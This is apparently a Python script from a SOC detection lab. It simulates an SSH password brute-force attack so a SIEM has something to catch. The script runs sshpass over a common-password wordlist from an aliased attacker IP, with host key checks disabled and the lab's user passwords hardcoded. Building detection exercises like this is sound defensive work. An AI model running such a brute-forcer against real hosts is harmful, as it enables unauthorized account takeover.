#!/usr/bin/env python3
"""
The noisy attack the SIEM is supposed to catch.

Brute forces ONE SSH user from a SINGLE attacker source IP (default 10.10.66.66) — a wall of
`Failed password` from one IP, then one `Accepted password` (the breach) when the real password is
reached. Functionally equivalent to:  hydra -l <user> -P wordlist ssh://<target>

Run it on demand (the benign `sim` keeps running as background noise):
    docker exec soc-sim python /opt/bruteforce.py            # brute forces admin
    docker exec soc-sim python /opt/bruteforce.py jdoe       # a different user
    docker exec soc-sim python /opt/bruteforce.py admin 10.10.99.13   # custom attacker IP
"""
import os, subprocess, sys

TARGET      = os.environ.get("TARGET_HOST", "10.10.0.10")
IFACE       = os.environ.get("SIM_IFACE", "eth0")
USER        = sys.argv[1] if len(sys.argv) > 1 else "admin"
ATTACKER_IP = sys.argv[2] if len(sys.argv) > 2 else "10.10.66.66"

REAL = {"admin": "Admin123", "jdoe": "Password1", "asmith": "Spring2024",
        "mwilson": "Hunter2024", "banalyst": "Analyst24", "svcbackup": "Backup2024"}.get(USER)

# a small rockyou-style list; the real password is appended so the run ends in a breach
WORDLIST = ["123456", "password", "12345678", "qwerty", "abc123", "monkey", "letmein", "dragon",
            "111111", "baseball", "iloveyou", "trustno1", "sunshine", "master", "welcome", "shadow",
            "ashley", "football", "jesus", "michael", "ninja", "mustang", "password1", "admin",
            "root", "toor", "changeme", "qwerty123", "1q2w3e4r", "superman", "hunter", "summer2024",
            "Passw0rd", "P@ssw0rd", "letmein123", "access", "flower", "loveme", "password123",
            "000000", "1234", "test", "guest", "qwertyuiop", "starwars"]

SSH_OPTS = ["-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=6", "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no", "-o", "NumberOfPasswordPrompts=1"]


def add_alias(ip):
    subprocess.run(["ip", "addr", "add", f"{ip}/16", "dev", IFACE],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def try_pw(pw):
    r = subprocess.run(["sshpass", "-p", pw, "ssh", "-b", ATTACKER_IP, *SSH_OPTS,
                        f"{USER}@{TARGET}", "true"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return r.returncode == 0


def main():
    add_alias(ATTACKER_IP)
    pwlist = list(WORDLIST) + ([REAL] if REAL else [])
    print(f"[brute] {USER}@{TARGET} from {ATTACKER_IP} — {len(pwlist)} passwords")
    for n, pw in enumerate(pwlist, 1):
        if try_pw(pw):
            print(f"[brute] CRACKED after {n} tries -> {USER}:{pw}  (Accepted password = breach)")
            return
        if n % 10 == 0:
            print(f"[brute] {n} failed so far...")
    print(f"[brute] done — {len(pwlist)} attempts, not cracked")


if __name__ == "__main__":
    main()
